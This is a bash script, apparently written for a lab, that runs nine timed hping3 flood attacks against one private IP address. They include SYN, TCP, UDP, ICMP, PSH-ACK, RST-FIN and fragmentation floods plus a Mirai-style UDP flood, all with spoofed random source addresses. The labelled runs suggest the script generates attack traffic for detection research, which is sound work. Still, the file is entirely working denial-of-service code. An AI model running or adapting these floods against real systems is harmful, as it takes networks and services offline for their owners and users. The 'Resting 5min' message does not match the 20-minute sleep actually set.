#!/bin/bash
# Full DDoS + Mirai Attack Script
# DDOS_MODE must be True, disconnect SSH first!
TARGET="192.168.1.215"
BREAK=1200

log() { echo "[$(date +'%H:%M:%S')] $1 - $2"; }
rest() { echo "  Resting 5min..."; sleep $BREAK; }

echo "========================================"
echo "Full DDoS + Mirai Attack Script"
echo "Start: $(date)"
echo "========================================"

echo ""; echo "=== [1/9] DDoS_SYN_Flood ==="
log "DDoS_SYN_Flood" "start"
timeout 240 hping3 --flood --rand-source -S -p 80 $TARGET -q
log "DDoS_SYN_Flood" "end"
rest

echo ""; echo "=== [2/9] DDoS_TCP_Flood ==="
log "DDoS_TCP_Flood" "start"
timeout 240 hping3 --flood --rand-source -p 80 $TARGET -q
log "DDoS_TCP_Flood" "end"
rest

echo ""; echo "=== [3/9] DDoS_UDP_Flood ==="
log "DDoS_UDP_Flood" "start"
timeout 30 hping3 --flood --rand-source --udp -p 5000 $TARGET -q
log "DDoS_UDP_Flood" "end"
rest

echo ""; echo "=== [4/9] DDoS_ICMP_Flood ==="
log "DDoS_ICMP_Flood" "start"
timeout 30 hping3 --flood --rand-source -1 $TARGET -q
log "DDoS_ICMP_Flood" "end"
rest

echo ""; echo "=== [5/9] DDoS_PSHACK_Flood ==="
log "DDoS_PSHACK_Flood" "start"
timeout 240 hping3 --flood --rand-source -PA -p 80 $TARGET -q
log "DDoS_PSHACK_Flood" "end"
rest

echo ""; echo "=== [6/9] DDoS_RSTFIN_Flood ==="
log "DDoS_RSTFIN_Flood" "start"
timeout 240 hping3 --flood --rand-source -RF -p 80 $TARGET -q
log "DDoS_RSTFIN_Flood" "end"
rest

echo ""; echo "=== [7/9] DDoS_ACK_Fragmentation ==="
log "DDoS_ACK_Fragmentation" "start"
timeout 240 hping3 --flood --rand-source -A -f -p 80 $TARGET -q
log "DDoS_ACK_Fragmentation" "end"
rest

echo ""; echo "=== [8/9] Mirai_UDPPlain ==="
log "Mirai_UDPPlain" "start"
timeout 30 hping3 --flood --rand-source --udp -p 80 -d 32 $TARGET -q
log "Mirai_UDPPlain" "end"
rest

echo ""; echo "=== [9/9] DDoS_UDP_Fragmentation ==="
log "DDoS_UDP_Fragmentation" "start"
timeout 30 hping3 --flood --rand-source --udp -f -d 1200 -p 5000 $TARGET -q
log "DDoS_UDP_Fragmentation" "end"

echo ""
echo "========================================"
echo "All DDoS attacks complete!"
echo "End: $(date)"
echo "========================================"
